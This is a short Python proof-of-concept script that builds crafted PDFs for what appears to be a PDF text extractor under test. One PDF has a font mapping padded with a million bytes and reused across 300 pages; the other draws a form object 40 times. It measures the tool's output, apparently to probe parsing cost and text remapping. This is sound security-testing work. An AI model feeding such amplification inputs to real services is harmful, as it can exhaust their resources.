import sys
src=open(sys.argv[3]).read(); exec(src.split("t=sys.argv[2]")[0])
tu=b'/CIDInit begincmap 1 beginbfchar <0041> <005A> endbfchar endcmap'+b' '*1_000_000
T=b'BT /F1 10 Tf 100 700 Td (\000A) Tj ET\n'
o={1:b'<< /Type /Catalog /Pages 2 0 R >>',4:st(T),5:b'<< /Type /Font /Subtype /Type0 /BaseFont /A /Encoding /Identity-H /DescendantFonts [7 0 R] /ToUnicode 6 0 R >>',6:st(tu),7:b'<< /Type /Font /Subtype /CIDFontType2 /BaseFont /A >>'}
kids=[]
for i in range(300):
    kids.append(b'%d 0 R'%(10+i)); o[10+i]=b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>'
o[2]=b'<< /Type /Pages /Kids ['+b' '.join(kids)+b'] /Count 300 >>'
p=f'{S}/poc/recharge2.pdf';open(p,'wb').write(pdf(o))
t=subprocess.run([BIN,'extract','--format','text',p],capture_output=True).stdout.decode()
print('Z',t.count('Z'),'A',t.count('A'),'rc ok',len(t))
form=base(b'q 1 0 0 1 0 0 cm /X Do Q\n'*0+b''.join(b'q 1 0 0 1 %d 0 cm /X Do Q\n'%i for i in range(40)),res=b'/Font << /F1 5 0 R >> /XObject << /X 6 0 R >>',extra={6:st(b'BT /F1 10 Tf 10 10 Td (Cell) Tj ET',b'/Type /XObject /Subtype /Form /BBox [0 0 99 99]')})
p=f'{S}/poc/f40.pdf';open(p,'wb').write(pdf(form))
print('forms emitted',subprocess.run([H,p],capture_output=True).stdout.decode().count('Cell'))
